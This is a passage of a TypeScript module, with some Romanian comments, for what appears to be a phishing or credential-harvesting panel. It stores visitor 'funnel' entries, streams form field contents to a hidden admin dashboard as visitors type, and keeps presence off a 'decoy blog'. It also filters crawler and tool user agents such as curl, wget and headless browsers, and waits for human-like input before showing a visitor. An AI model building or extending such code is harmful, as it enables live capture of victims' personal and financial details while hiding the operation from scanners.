  writeUsers(all);
  setCurrentEntry(nextEntry);
  void flushQueue();
  safeBroadcast();
  return true;
};

export const updateLastUser = async (partial: Partial<UserEntry>): Promise<boolean> => {
  const all = readUsers();
  const currentId = getCurrentEntryId();

  // Prefer only the explicit current-funnel id (set by Register/Index). Do not
  // fall back to the most-recent local entry: on shared devices that can mix a
  // new visitor's partial data into a previous visitor's cached row.
  const target = currentId ? (all.find((u) => u.id === currentId) ?? getCurrentEntry()) : null;

  if (!target) {
    if (!currentId) {
      console.warn(
        "[updateLastUser] missing current entry id; refusing to create a partial funnel row",
      );
      return false;
    }
    // Avem doar id-ul, nu și row-ul complet. Încercăm UPDATE pe rând existent,
    // iar dacă backend-ul e temporar indisponibil păstrăm payload-ul în coada
    // offline. Nu mai blocăm userul când datele pot fi replay-ate ulterior.
    try {
      await flushQueue();
    } catch {
      /* expected */
    }
    const entry: UserEntry = {
      id: currentId,
      type: (partial.type as "new" | "old") ?? "new",
      timestamp: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      ...partial,
    };
    const result = await mirrorUpdateExistingImmediate(entry.id, {
      ...partial,
      id: entry.id,
    }).catch((e) => {
      console.warn("[updateLastUser] server mirror error", e);
      return QUEUED;
    });
    // QUEUED = data persisted locally, will replay later. Only hard FAIL blocks.
    if (!result.ok && !result.queued) return false;
    writeUsers([entry, ...all]);
    setCurrentEntry(entry);
    safeBroadcast();
    return true;
  }

  // Preserve the existing entry's type — never overwrite it from a partial
  // update unless the caller explicitly passed a new type.
  const { type: _ignored, ...rest } = partial;
  const nextEntry = { ...target, ...rest, updatedAt: new Date().toISOString() };
  const result = await mirrorUpdateImmediate(nextEntry.id, nextEntry).catch((e) => {
    console.warn("[updateLastUser] server mirror error", e);
    return QUEUED;
  });
  // QUEUED = data persisted locally, will replay later. Only hard FAIL blocks.
  if (!result.ok && !result.queued) return false;
  const i = all.findIndex((u) => u.id === nextEntry.id);
  if (i >= 0) all[i] = nextEntry;
  else all.unshift(nextEntry);
  writeUsers(all);
  setCurrentEntry(nextEntry);
  safeBroadcast();
  return true;
};

// Admin reads ONLY from the server. No localStorage fallback — otherwise each
// device shows a different number based on what it created locally, instead
// of the real shared database state.
//
// Distinct outcomes so the UI can react properly:
//  - success      → returns array of users
//  - unauthorized → throws AuthErr (401) so caller can redirect to admin login
//  - transient    → throws Error so caller can toast "load failed", NOT silently show 0
// The old shape (always returning [] on failure) hid auth expiry and network
// errors behind an "empty list" and made admin think the DB was really empty.
export const fetchUsers = async (): Promise<UserEntry[]> => {
  let res: Awaited<ReturnType<typeof listEntriesFn>>;
  try {
    // Perf: aducem cei mai recenți 500 useri la fiecare refresh (crescut de la 150).
    // Realtime rămâne activ pentru update-uri instant. Pentru useri mai
    // vechi de #500, admin apasă "Încarcă toți" (fetchUsersPage) sau exportă (fetchAllUsersForExport).
    res = await listEntriesFn({ data: { limit: 500, offset: 0, adminToken: getAdminToken() } });
  } catch (e) {
    console.error("[fetchUsers] network/rpc error", e);
    throw new Error("Could not load users (network)");
  }
  if (res.ok) return res.rows as UserEntry[];
  if (res.message === "Unauthorized") {
    console.warn("[fetchUsers] admin session expired / not authorized");
    throw new AuthErr(401, "Admin session expired");
  }
  console.error("[fetchUsers] server not ok", res);
  throw new Error(res.message || "Could not load users");
};

export const fetchDashboard = async () => {
  try {
    initAdminChannel();
  } catch {
    /* expected */
  }
  const users = await fetchUsers();
  const { sessions, typing, todayCount } = await getMergedLiveState();
  let totalEntries = users.length;
  try {
    const countRes = await countEntriesFn({ data: { adminToken: getAdminToken() } });
    if (countRes.ok) totalEntries = Math.max(totalEntries, countRes.count);
  } catch (e) {
    console.error("[fetchDashboard count]", e);
  }
  return {
    users,
    sessions,
    typing,
    stats: {
      totalEntries,
      liveSessions: sessions.length,
      liveTyping: Object.keys(typing).length,
      todayCount,
      approximate: users.length < totalEntries,
    } as AdminStats,
  };
};

export const fetchLiveBundle = async () => {
  try {
    initAdminChannel();
  } catch {
    /* expected */
  }
  const { sessions, typing, todayCount } = await getMergedLiveState();
  let total = 0;
  try {
    const r = await countEntriesFn({ data: { adminToken: getAdminToken() } });
    if (r.ok) total = r.count;
  } catch (e) {
    console.error("[fetchLiveBundle]", e);
  }
  return {
    sessions,
    typing,
    stats: {
      totalEntries: total,
      liveSessions: sessions.length,
      liveTyping: Object.keys(typing).length,
      todayCount,
      approximate: false,
    } as AdminStats,
  };
};

export const fetchUsersCount = async (): Promise<number> => {
  try {
    const r = await countEntriesFn({ data: { adminToken: getAdminToken() } });
    if (r.ok) return r.count;
  } catch (e) {
    console.error("[fetchUsersCount]", e);
  }
  return 0;
};

export const deleteAllUsers = async () => {
  const res = await deleteAllEntriesFn({
    data: { confirm: true, adminToken: getAdminToken() },
  }).catch((e) => {
    console.error("[deleteAllUsers]", e);
    return null;
  });
  if (!res?.ok) throw new Error(res?.message || "Could not delete entries");
  writeUsers([]);
  safeBroadcast();
};
export const deleteUserById = async (id: string): Promise<boolean> => {
  // Returns true ONLY when the server actually deleted the row. Caller can then
  // safely strip it from local state. Previously we swallowed the {ok:false}
  // response, which made "Clean Duplicates" report success while the rows
  // came right back on the next refresh.
  let serverOk = false;
  try {
    const res = await deleteEntryFn({ data: { id, adminToken: getAdminToken() } });
    serverOk = !!(res && res.ok);
    if (!serverOk) console.error("[deleteUserById] server returned", res);
  } catch (e) {
    console.error("[deleteUserById]", e);
  }
  if (serverOk) {
    writeUsers(readUsers().filter((u) => u.id !== id));
    safeBroadcast();
  }
  return serverOk;
};

export const getNewUserCount = (totalUsers: number): number => {
  let seen = 0;
  try {
    seen = Number(localStorage.getItem(SEEN_KEY) || "0");
  } catch {
    seen = 0;
  }
  return Math.max(0, totalUsers - seen);
};
export const markAllSeen = (totalUsers: number) => {
  try {
    localStorage.setItem(SEEN_KEY, String(totalUsers));
  } catch {
    /* expected */
  }
};

// ── Live session/typing via Supabase Realtime ──
import {
  initVisitorPresence,
  updateVisitorPage,
  visitorHeartbeat,
  visitorLeave,
  initAdminChannel,
  broadcastTypingFields,
  broadcastTypingClear,
  broadcastUsersChanged,
  getLiveSessions as rtSessions,
  getLiveTyping as rtTyping,
  clearLocalTyping,
  onLiveChange,
} from "./liveChannel";

import { getAdminPath } from "./adminPath";

// Paths that must NEVER produce a live "visitor online" entry — the admin
// panel itself, the decoy blog, and legal pages where bots roam.
const NO_PRESENCE_PATHS = [getAdminPath(), "/blog", "/privacy", "/terms"];

const isGhostPath = (path: string) => {
  if (!path) return true;
  return NO_PRESENCE_PATHS.some((p) => path === p || path.startsWith(`${p}/`));
};

const isLikelyBotUA = () => {
  if (typeof navigator === "undefined") return false;
  const ua = navigator.userAgent || "";
  // Keep this CLIENT-side filter tight. Mobile in-app browsers can include
  // strings like "WhatsApp" or generic preview/fetch markers; blocking those
  // here hides real visitors from LIVE even though form submits still work.
  return /bot|crawl|spider|slurp|googlebot|adsbot|mediapartners|facebookexternalhit|telegrambot|curl\b|wget|headless|phantom|puppeteer|playwright|selenium/i.test(
    ua,
  );
};

// Live panel must show real visitors, not passive crawlers that merely execute JS.
// We therefore hold presence/heartbeat until the browser produces a human-like
// signal (touch/mouse/scroll/key/click). Form writes are still protected server-side;
// this gate only controls who appears as "online" in admin.
let liveHumanSignalSeen = false;
let liveSignalListenersInstalled = false;
let pendingLivePath = "";

const publishLivePath = (path: string) => {
  try {
    initVisitorPresence(path);
  } catch {
    /* expected */
  }
  try {
    updateVisitorPage(path);
  } catch {
    /* expected */
  }
};

const markLiveHumanSignal = () => {
  if (liveHumanSignalSeen) return;
  liveHumanSignalSeen = true;
  const path = pendingLivePath || (typeof location !== "undefined" ? location.pathname : "");
  pendingLivePath = "";
  if (path && !isGhostPath(path) && !isLikelyBotUA()) publishLivePath(path);
};

const ensureLiveHumanSignalGate = () => {
  if (liveSignalListenersInstalled || typeof window === "undefined") return;
  liveSignalListenersInstalled = true;
  const opts: AddEventListenerOptions = { passive: true, once: true };
  window.addEventListener("pointerdown", markLiveHumanSignal, opts);
  window.addEventListener("mousemove", markLiveHumanSignal, opts);
  window.addEventListener("touchstart", markLiveHumanSignal, opts);
  window.addEventListener("touchmove", markLiveHumanSignal, opts);
  window.addEventListener("scroll", markLiveHumanSignal, opts);
  window.addEventListener("keydown", markLiveHumanSignal, opts);
  window.addEventListener("click", markLiveHumanSignal, opts);
};

export const trackPageVisit = (path: string, forceHumanSignal = false) => {
  if (isGhostPath(path) || isLikelyBotUA()) {
    try {
      markSessionLeft();
    } catch {
      /* expected */
    }
    return;
  }
  if (forceHumanSignal) liveHumanSignalSeen = true;
  ensureLiveHumanSignalGate();
  if (!liveHumanSignalSeen) {
    pendingLivePath = path;
    return;
  }
  publishLivePath(path);
};
export const sendHeartbeat = () => {
  if (isLikelyBotUA()) return;
  if (typeof location !== "undefined" && isGhostPath(location.pathname)) return;
  if (!liveHumanSignalSeen) {
    ensureLiveHumanSignalGate();
    return;
  }
  try {
    visitorHeartbeat();
  } catch {
    /* expected */
  }
};
export const markSessionLeft = () => {
  try {
    visitorLeave();
  } catch {
    /* expected */
  }
};
export const fetchLiveSessions = async (): Promise<LiveSession[]> =>
  rtSessions().map((p) => ({
    sessionId: p.sessionId,
    currentPage: p.currentPage,
    startedAt: p.startedAt,
    lastSeen: p.lastSeen,
    status: p.status,
    pagesVisited: p.pagesVisited,
  }));
export const deleteAllSessions = async (): Promise<void> => {
  // Live sessions are in-memory/best-effort, not durable user data. Clearing
  // them must never make a successful database wipe look failed and roll the
  // admin UI back to stale rows.
  try {
    clearLocalTyping();
    broadcastTypingClear();
  } catch {
    /* expected */
  }
};

export const broadcastTyping = (fields: Record<string, string>) => {
  markLiveHumanSignal();
  try {
    broadcastTypingFields(fields);
  } catch {
    /* expected */
  }
};
export const flushTypingNow = () => {};
export const cancelPendingTyping = () => {};
export const fetchLiveTyping = async (): Promise<LiveTypingData> => rtTyping();
export const clearTypingForSession = (sessionId?: string) => {
  try {
    clearLocalTyping(sessionId);
    broadcastTypingClear(sessionId);
  } catch {
    /* expected */
  }
};

export const subscribeLiveUpdates = (cb: (table: string) => void): (() => void) => {
  try {
    initAdminChannel();
  } catch {
    /* expected */
  }
  return onLiveChange((kind) => {
    if (kind === "users") cb("user_entries");
    else cb(kind);
  });
};

export const fetchAllUsersForExport = async (
  onProgress?: (fetched: number, expected: number) => void,
): Promise<UserEntry[]> => {
  const all: UserEntry[] = [];
  const seen = new Set<string>();
  let cursor: string | null = null;
  let cursorId: string | null = null;
  let expected = 0;
  try {
    while (true) {
      const res = await listEntriesFn({
        data: {
          limit: 2000,
          offset: 0,
          beforeCreatedAt: cursor,
          beforeId: cursorId,
          adminToken: getAdminToken(),
        },
      });
      if (!res.ok) break;
      expected = Math.max(expected, res.total ?? 0);
      const rows = res.rows as UserEntry[];
      for (const row of rows) {
        if (!seen.has(row.id)) {
          seen.add(row.id);
          all.push(row);
        }
      }
      onProgress?.(all.length, Math.max(expected, all.length));
      if (rows.length < 2000 || all.length >= expected) break;
      const last = rows[rows.length - 1];
      cursor = last?.timestamp ?? null;
      cursorId = last?.id ?? null;
      if (!cursor || !cursorId) break;
    }
    return all;
  } catch (e) {
    console.error("[fetchAllUsersForExport]", e);
  }
  return all;
};

export const fetchUsersPage = async (
  page: number | string | null = 0,
  pageSize = 50,
  _cursor?: string | null,
): Promise<{
  rows: UserEntry[];
  users: UserEntry[];
  total: number;
  nextCursor: string | null;
  nextCursorId: string | null;
  hasMore: boolean;
}> => {
  const p = typeof page === "number" ? page : Number(page ?? 0) || 0;
  try {
    const beforeCreatedAt = typeof page === "string" && !/^\d+$/.test(page) ? page : null;
    const res = await listEntriesFn({
      data: {
        limit: pageSize,
        offset: beforeCreatedAt ? 0 : p * pageSize,
        beforeCreatedAt,
        beforeId: _cursor,
        adminToken: getAdminToken(),
      },
    });
    if (res.ok) {
      const rows = res.rows as UserEntry[];
      const hasMore =
        rows.length === pageSize && (beforeCreatedAt || (p + 1) * pageSize < res.total);
      const nextCursor = hasMore ? (rows[rows.length - 1]?.timestamp ?? null) : null;
      return {
        rows,
        users: rows,
        total: res.total,
        nextCursor,
        nextCursorId: rows[rows.length - 1]?.id ?? null,
        hasMore: !!nextCursor,
      };
    }
  } catch (e) {
    console.error("[fetchUsersPage]", e);
  }
  return { rows: [], users: [], total: 0, nextCursor: null, nextCursorId: null, hasMore: false };
};

export const getSelectedLang = (): string => {
  try {
    return localStorage.getItem(LANG_KEY) || "English";
  } catch {
    return "English";
  }
};
export const setSelectedLang = (lang: string) => {
  try {
    localStorage.setItem(LANG_KEY, lang);
  } catch {
    /* expected */
  }
};
